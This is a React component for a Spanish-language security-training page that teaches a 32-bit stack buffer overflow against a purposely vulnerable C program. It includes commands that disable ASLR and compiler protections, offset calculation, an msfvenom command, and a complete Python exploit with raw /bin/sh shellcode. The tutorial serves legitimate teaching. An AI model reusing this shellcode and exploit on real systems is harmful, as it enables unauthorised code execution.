// frontend/src/components/Hackademy/pages/Buffer.jsx
import React, { useState } from 'react';
import './pages.css';

const Buffer = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      {/* Header */}
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Explotación &gt; Buffer Overflow
        </div>
        <h1 className="tutorial-title">Buffer Overflow en C/C++</h1>
        <p className="tutorial-subtitle">
          Desbordamiento de búfer en sistemas de 32 bits: fundamentos del stack, identificación de vulnerabilidades y construcción de exploits.
        </p>
        <div className="tutorial-meta">
          <span>🕒 30 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Explotación, C/C++, x86</span>
        </div>
      </header>

      {/* Contenido principal */}
      <main className="tutorial-content">
        
        {/* ADVERTENCIA */}
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA: FINES EDUCATIVOS ÚNICAMENTE</strong>
          <p>Este material debe ser practicado exclusivamente en entornos controlados como máquinas virtuales propias o laboratorios CTF. La explotación de sistemas sin autorización es ilegal.</p>
        </div>

        {/* METÁFORA INICIAL - PARA FACILITAR LA COMPRENSIÓN */}
        <h2>🧠 Entendiendo el concepto con una metáfora</h2>
        <p>
          Imagina que tienes una hoja de papel con espacios para escribir exactamente <strong>10 palabras</strong>. 
          Esa hoja es tu <strong>búfer</strong>. Al lado de esa hoja, tienes una nota que dice: 
          <strong>"Cuando termines de escribir, continúa trabajando en la página 5"</strong>. Esa nota es tu <strong>dirección de retorno</strong>.
        </p>
        <p>
          Ahora, alguien te dice que escribas 15 palabras en esa hoja. Como solo hay espacio para 10, 
          las 5 palabras adicionales <strong>se desbordan</strong> y empiezan a tapar la nota que está al lado.
          Si esas 5 palabras son instrucciones como <strong>"ignora la página 5, mejor ve a la página 10"</strong>, 
          cuando termines de escribir, en lugar de ir a la página 5, irás a la página 10.
        </p>
        <p>
          En un programa ocurre exactamente lo mismo: el <strong>búfer</strong> es un espacio limitado, 
          la <strong>dirección de retorno</strong> es la nota que indica a dónde ir después, y el <strong>desbordamiento</strong>
          permite modificar esa nota para redirigir la ejecución hacia donde nosotros queramos (normalmente nuestro <strong>shellcode</strong>).
        </p>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Hoja con 10 espacios</strong> → Buffer de 64 bytes en memoria</li>
            <li><strong>Nota "ve a la página 5"</strong> → Dirección de retorno almacenada en el stack</li>
            <li><strong>Escribir 15 palabras</strong> → Enviar más datos de los que caben</li>
            <li><strong>Palabras que tapan la nota</strong> → Datos que sobrescriben la dirección de retorno</li>
            <li><strong>"Ve a la página 10"</strong> → Nueva dirección que apunta a nuestro shellcode</li>
          </ul>
        </div>

        {/* CONCEPTO TÉCNICO */}
        <h2>📐 Definición técnica</h2>
        <p>
          Un buffer overflow (desbordamiento de búfer) ocurre cuando un programa escribe más datos en un área de memoria contigua (búfer) de los que esta puede contener. Los datos excedentes terminan sobrescribiendo posiciones de memoria adyacentes, lo que puede alterar el flujo de ejecución del programa.
        </p>
        <p>
          Cuando un atacante controla estos datos, puede modificar la dirección de retorno de una función para redirigir la ejecución hacia código arbitrario (shellcode), tomando así control del proceso.
        </p>

        {/* CONCEPTOS CLAVE */}
        <h2>🗺️ Estructura de memoria involucrada</h2>
        <p>Para comprender la explotación es necesario conocer los siguientes elementos:</p>
        
        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(200px, 1fr))', gap: '1rem', margin: '2rem 0' }}>
          <div style={{ backgroundColor: 'var(--color-bg-secondary)', border: '1px solid var(--color-border)', borderRadius: 'var(--radius-md)', padding: '1.5rem' }}>
            <div style={{ fontSize: '2rem', marginBottom: '0.5rem' }}>📋</div>
            <h4 style={{ color: 'var(--color-primary)', margin: '0.5rem 0' }}>Buffer</h4>
            <p style={{ fontSize: '0.9rem' }}>Espacio de memoria reservado para almacenar datos temporalmente (variables locales, entradas de usuario, etc.).</p>
          </div>
          <div style={{ backgroundColor: 'var(--color-bg-secondary)', border: '1px solid var(--color-border)', borderRadius: 'var(--radius-md)', padding: '1.5rem' }}>
            <div style={{ fontSize: '2rem', marginBottom: '0.5rem' }}>📍</div>
            <h4 style={{ color: 'var(--color-primary)', margin: '0.5rem 0' }}>Dirección de Retorno</h4>
            <p style={{ fontSize: '0.9rem' }}>Dirección almacenada en el stack que indica a dónde debe volver la ejecución al finalizar una función.</p>
          </div>
          <div style={{ backgroundColor: 'var(--color-bg-secondary)', border: '1px solid var(--color-border)', borderRadius: 'var(--radius-md)', padding: '1.5rem' }}>
            <div style={{ fontSize: '2rem', marginBottom: '0.5rem' }}>💉</div>
            <h4 style={{ color: 'var(--color-primary)', margin: '0.5rem 0' }}>Shellcode</h4>
            <p style={{ fontSize: '0.9rem' }}>Código máquina diseñado para ejecutar una acción específica, típicamente lanzar una shell (/bin/sh).</p>
          </div>
        </div>

        {/* STACK VISUAL */}
        <h2>📊 Organización del Stack</h2>
        <p>
          El stack se organiza en frames (marcos) que se crean al invocar una función. Cada frame contiene las variables locales y la dirección de retorno.
        </p>

        <div className="note-box" style={{ padding: '1rem' }}>
          <strong>🧱 Estructura de un stack frame:</strong>
          <div style={{ display: 'flex', justifyContent: 'center', marginTop: '1.5rem' }}>
            <div style={{ 
              fontFamily: 'var(--font-mono)', 
              width: '100%', 
              maxWidth: '400px', 
              border: '2px solid var(--color-border)', 
              borderRadius: 'var(--radius-lg)',
              overflow: 'hidden'
            }}>
              {/* Direcciones altas */}
              <div style={{ backgroundColor: '#1a1a1a', padding: '0.5rem', textAlign: 'center', borderBottom: '1px solid var(--color-border)', color: 'var(--color-text-secondary)' }}>
                Direcciones altas
              </div>
              
              {/* Return Address */}
              <div style={{ backgroundColor: 'rgba(255, 68, 68, 0.2)', padding: '1rem', borderBottom: '1px solid var(--color-border)', borderLeft: '4px solid var(--color-primary)' }}>
                <strong style={{ color: 'var(--color-primary)' }}>Dirección de Retorno</strong>
                <div style={{ fontSize: '0.8rem', color: 'var(--color-text-secondary)' }}>Punto de control - objetivo de la explotación</div>
              </div>
              
              {/* Buffer */}
              <div style={{ backgroundColor: '#2a2a2a', padding: '1rem', borderBottom: '1px solid var(--color-border)' }}>
                <strong style={{ color: '#0f0' }}>Buffer (char[64])</strong>
                <div style={{ fontSize: '0.8rem', color: 'var(--color-text-secondary)' }}>Capacidad: 64 bytes - punto de desbordamiento</div>
              </div>
              
              {/* Direcciones bajas */}
              <div style={{ backgroundColor: '#1a1a1a', padding: '0.5rem', textAlign: 'center', color: 'var(--color-text-secondary)' }}>
                Direcciones bajas
              </div>
            </div>
          </div>
          <p style={{ textAlign: 'center', fontSize: '0.9rem', marginTop: '1rem' }}>
            El desbordamiento del buffer permite sobrescribir la dirección de retorno.
          </p>
        </div>

        {/* CÓDIGO VULNERABLE */}
        <h2>💻 Programa Vulnerable (vuln.c)</h2>

        <div className="code-block">
          <div className="code-header">
            <span>vuln.c</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('#include <stdio.h>\n#include <string.h>\n\nvoid vulnerable(char *input) {\n    char buffer[64];\n    strcpy(buffer, input);\n    printf("Contenido: %s\\n", buffer);\n}\n\nint main(int argc, char *argv[]) {\n    if(argc > 1) {\n        vulnerable(argv[1]);\n        printf("Programa terminado\\n");\n    }\n    return 0;\n}', 'code-base')}
            >
              {copied === 'code-base' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>{`#include <stdio.h>
#include <string.h>

void vulnerable(char *input) {
    char buffer[64];               // Buffer de 64 bytes
    strcpy(buffer, input);          // Copia sin verificar límites
    printf("Contenido: %s\\n", buffer);
}

int main(int argc, char *argv[]) {
    if(argc > 1) {
        vulnerable(argv[1]);
        printf("Programa terminado\\n");
    }
    return 0;
}`}</code></pre>
        </div>

        <div className="note-box">
          <strong>🔍 Punto crítico:</strong>
          <p>La función <code>strcpy()</code> no realiza comprobación de límites. Si el argumento supera los 64 bytes, se produce desbordamiento.</p>
        </div>

        {/* PREPARACIÓN DEL ENTORNO */}
        <h2>⚙️ Configuración del Laboratorio</h2>
        <p>Los sistemas modernos incluyen protecciones que deben desactivarse para prácticas educativas:</p>

        <div className="code-block">
          <div className="code-header">
            <span>Comandos de preparación</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# Desactivar ASLR\necho 0 | sudo tee /proc/sys/kernel/randomize_va_space\n\n# Compilar sin protecciones\ngcc -m32 -fno-stack-protector -z execstack -no-pie -o vuln vuln.c', 'code-setup')}
            >
              {copied === 'code-setup' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>{`# Desactivar ASLR (direcciones fijas)
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space

# Compilar para 32 bits sin protecciones
gcc -m32 -fno-stack-protector -z execstack -no-pie -o vuln vuln.c

# Instalar soporte 32 bits si es necesario
sudo apt-get install gcc-multilib`}</code></pre>
        </div>

        <div className="tip-box">
          <strong>📌 Flags de compilación:</strong>
          <ul>
            <li><code>-fno-stack-protector</code>: Desactiva canarios</li>
            <li><code>-z execstack</code>: Permite ejecución en stack</li>
            <li><code>-m32</code>: Compilación a 32 bits</li>
          </ul>
        </div>

        {/* PROCESO DE EXPLOTACIÓN */}
        <h2>📈 Proceso de Explotación</h2>

        {/* PASO 1: CRASH */}
        <h3>Paso 1: Verificación del desbordamiento</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Prueba inicial</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('./vuln $(python -c "print(\'A\'*100)")', 'code-crash')}
            >
              {copied === 'code-crash' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>{`# Enviar 100 bytes
./vuln $(python -c "print('A'*100)")

# Salida esperada:
# Violación de segmento (core dumped)`}</code></pre>
        </div>

        <p>El programa termina en segmentation fault porque se ha sobrescrito la dirección de retorno con 0x41414141 ('AAAA'), una dirección inválida.</p>

        {/* PASO 2: OFFSET */}
        <h3>Paso 2: Determinación del offset</h3>
        <p>Se necesita conocer la distancia exacta entre el inicio del buffer y la dirección de retorno.</p>

        <div className="code-block">
          <div className="code-header">
            <span>Cálculo del offset</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# Crear patrón\n/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 100\n\n# Ejecutar con patrón\n./vuln Aa0Aa1Aa2Aa3Aa4...\n\n# Obtener EIP del crash (0x41306141)\n\n# Calcular offset\n/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 0x41306141', 'code-offset')}
            >
              {copied === 'code-offset' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>{`# Generar patrón único de 100 bytes
pattern_create.rb -l 100
# Salida: Aa0Aa1Aa2Aa3Aa4Aa5Aa6... (secuencia única)

# Ejecutar el programa con el patrón
./vuln Aa0Aa1Aa2Aa3Aa4Aa5Aa6...

# El programa crashea. Obtener valor del EIP (ej: 0x41306141)
# Calcular offset:
pattern_offset.rb -q 0x41306141
# Resultado: [*] Exact match at offset 76

# Verificación:
./vuln $(python -c "print('A'*76 + 'BBBB')")
# EIP debe ser 0x42424242`}</code></pre>
        </div>

        {/* PASO 3: SHELLCODE */}
        <h3>Paso 3: Generación de shellcode</h3>
        <p>El shellcode contiene las instrucciones máquina para ejecutar /bin/sh.</p>

        <div className="code-block">
          <div className="code-header">
            <span>Shellcode con msfvenom</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('msfvenom -p linux/x86/exec CMD=/bin/sh -f python -b "\\x00"', 'code-shellcode')}
            >
              {copied === 'code-shellcode' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>{`# Generar shellcode evitando bytes nulos
msfvenom -p linux/x86/exec CMD=/bin/sh -f python -b "\\x00"`}</code></pre>
        </div>

        {/* PASO 4: ESTRUCTURA DEL PAYLOAD */}
        <h3>Paso 4: Estructura del payload</h3>
        
        <div style={{ backgroundColor: 'var(--color-bg-secondary)', padding: '1.5rem', borderRadius: 'var(--radius-lg)', margin: '1.5rem 0' }}>
          <div style={{ display: 'flex', flexDirection: 'column', gap: '0.8rem' }}>
            <div style={{ display: 'flex', alignItems: 'center' }}>
              <div style={{ width: '120px', color: 'var(--color-primary)' }}>1. NOP sled</div>
              <div style={{ flex: 1, backgroundColor: '#2d4a2d', padding: '0.5rem 1rem', borderRadius: '4px' }}>\x90 * 50</div>
            </div>
            <div style={{ display: 'flex', alignItems: 'center' }}>
              <div style={{ width: '120px', color: 'var(--color-primary)' }}>2. Shellcode</div>
              <div style={{ flex: 1, backgroundColor: '#4a2d2d', padding: '0.5rem 1rem', borderRadius: '4px' }}>código máquina (~30 bytes)</div>
            </div>
            <div style={{ display: 'flex', alignItems: 'center' }}>
              <div style={{ width: '120px', color: 'var(--color-primary)' }}>3. Relleno</div>
              <div style={{ flex: 1, backgroundColor: '#3d3d3d', padding: '0.5rem 1rem', borderRadius: '4px' }}>'A' * (76 - NOP - shellcode)</div>
            </div>
            <div style={{ display: 'flex', alignItems: 'center' }}>
              <div style={{ width: '120px', color: 'var(--color-primary)' }}>4. Ret address</div>
              <div style={{ flex: 1, backgroundColor: '#4a2d7a', padding: '0.5rem 1rem', borderRadius: '4px' }}>dirección al NOP sled</div>
            </div>
          </div>
        </div>

        {/* PASO 5: EXPLOIT COMPLETO */}
        <h3>Paso 5: Exploit final (Python)</h3>

        <div className="code-block">
          <div className="code-header">
            <span>exploit.py</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`#!/usr/bin/env python3
import struct

# Configuración
offset = 76
ret_addr = 0xbffff450  # Dirección del buffer (obtener con GDB)
nop_sled = b"\\x90" * 50

# Shellcode (linux/x86/exec)
shellcode = b""
shellcode += b"\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73"
shellcode += b"\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89"
shellcode += b"\\xe3\\x50\\x53\\x89\\xe1\\xb0\\x0b"
shellcode += b"\\xcd\\x80"

# Construcción
payload = nop_sled + shellcode
payload += b"A" * (offset - len(payload))
payload += struct.pack("<I", ret_addr)

# Guardar
with open("payload.bin", "wb") as f:
    f.write(payload)

print(f"[+] Payload generado ({len(payload)} bytes)")`, 'code-exploit')}
            >
              {copied === 'code-exploit' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>{`#!/usr/bin/env python3
import struct

# Configuración
offset = 76                    # Offset encontrado
ret_addr = 0xbffff450          # Dirección del buffer (ajustar con GDB)
nop_sled = b"\\x90" * 50        # NOP sled

# Shellcode para /bin/sh
shellcode = b""
shellcode += b"\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73"
shellcode += b"\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89"
shellcode += b"\\xe3\\x50\\x53\\x89\\xe1\\xb0\\x0b"
shellcode += b"\\xcd\\x80"

# Construcción del payload
payload = nop_sled + shellcode
payload += b"A" * (offset - len(payload))
payload += struct.pack("<I", ret_addr)

# Guardar payload
with open("payload.bin", "wb") as f:
    f.write(payload)

print(f"[+] Payload generado ({len(payload)} bytes)")`}</code></pre>
        </div>

        <div className="note-box">
          <strong>🔧 Obtención de ret_addr con GDB:</strong>
          <pre style={{ background: '#0a0a0a', padding: '0.5rem', borderRadius: '4px', marginTop: '0.5rem' }}>
gdb ./vuln
break vulnerable
run AAAA
p &buffer
# Usar la dirección mostrada (ej: 0xbffff450)
          </pre>
        </div>

        {/* PASO 6: EJECUCIÓN */}
        <h3>Paso 6: Ejecución del exploit</h3>

        <div className="code-block">
          <div className="code-header">
            <span>Lanzamiento</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('python3 exploit.py\n./vuln $(cat payload.bin)', 'code-run')}
            >
              {copied === 'code-run' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>{`# Generar payload
python3 exploit.py

# Ejecutar
./vuln $(cat payload.bin)

# Si el exploit funciona, se obtiene una shell:
$ whoami
$ id`}</code></pre>
        </div>

        {/* SOLUCIÓN DE PROBLEMAS */}
        <h2>🐛 Resolución de problemas</h2>

        <div className="warning-box">
          <strong>Error: Segmentation fault sin shell</strong>
          <p><strong>Causa:</strong> Dirección de retorno incorrecta.</p>
          <p><strong>Solución:</strong> Verificar con GDB y probar offsets ±4, ±8, ±16.</p>
        </div>

        <div className="warning-box">
          <strong>Error: Programa se ejecuta sin crash ni shell</strong>
          <p><strong>Causa:</strong> Bytes nulos en shellcode.</p>
          <p><strong>Solución:</strong> Regenerar con <code>-b "\\x00"</code>.</p>
        </div>

        <div className="warning-box">
          <strong>Error: Offset incorrecto</strong>
          <p><strong>Causa:</strong> Padding del compilador.</p>
          <p><strong>Solución:</strong> Recalcular offset con pattern_offset.</p>
        </div>

        {/* PROTECCIONES MODERNAS */}
        <h2>🛡️ Protecciones actuales</h2>

        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(250px, 1fr))', gap: '1rem', margin: '2rem 0' }}>
          <div style={{ backgroundColor: 'var(--color-bg-secondary)', border: '1px solid var(--color-border)', borderRadius: 'var(--radius-md)', padding: '1rem' }}>
            <h4 style={{ color: 'var(--color-primary)' }}>Stack Canaries</h4>
            <p>Valor centinela entre buffer y return address. Si se modifica, el programa aborta.</p>
          </div>
          <div style={{ backgroundColor: 'var(--color-bg-secondary)', border: '1px solid var(--color-border)', borderRadius: 'var(--radius-md)', padding: '1rem' }}>
            <h4 style={{ color: 'var(--color-primary)' }}>NX / DEP</h4>
            <p>El stack no es ejecutable. El shellcode no puede ejecutarse directamente.</p>
          </div>
          <div style={{ backgroundColor: 'var(--color-bg-secondary)', border: '1px solid var(--color-border)', borderRadius: 'var(--radius-md)', padding: '1rem' }}>
            <h4 style={{ color: 'var(--color-primary)' }}>ASLR</h4>
            <p>Aleatorización de direcciones de memoria. Las direcciones cambian en cada ejecución.</p>
          </div>
        </div>

        <p>Para sistemas con estas protecciones se requieren técnicas avanzadas: <strong>Ret2libc</strong>, <strong>ROP</strong> o <strong>information leaks</strong>.</p>

        {/* REFERENCIAS */}
        <h2>📚 Recursos adicionales</h2>
        <ul>
          <li><a href="https://exploit.education/phoenix/" target="_blank">Exploit Education Phoenix</a> - Laboratorios prácticos</li>
          <li><a href="https://www.corelan.be/index.php/2009/07/19/exploit-writing-tutorial-part-1-stack-based-overflows/" target="_blank">Corelan Exploit Writing</a> - Tutorial clásico</li>
          <li><a href="https://shell-storm.org/shellcode/" target="_blank">Shell-Storm</a> - Base de datos de shellcodes</li>
        </ul>

      </main>

      {/* Navegación */}
      <footer className="tutorial-navigation">
        <a href="/hackademy/hydra" className="nav-button prev">
          ← Hydra
        </a>
        <a href="/hackademy/nmap" className="nav-button next">
          Nmap →
        </a>
      </footer>
    </div>
  );
};

export default Buffer;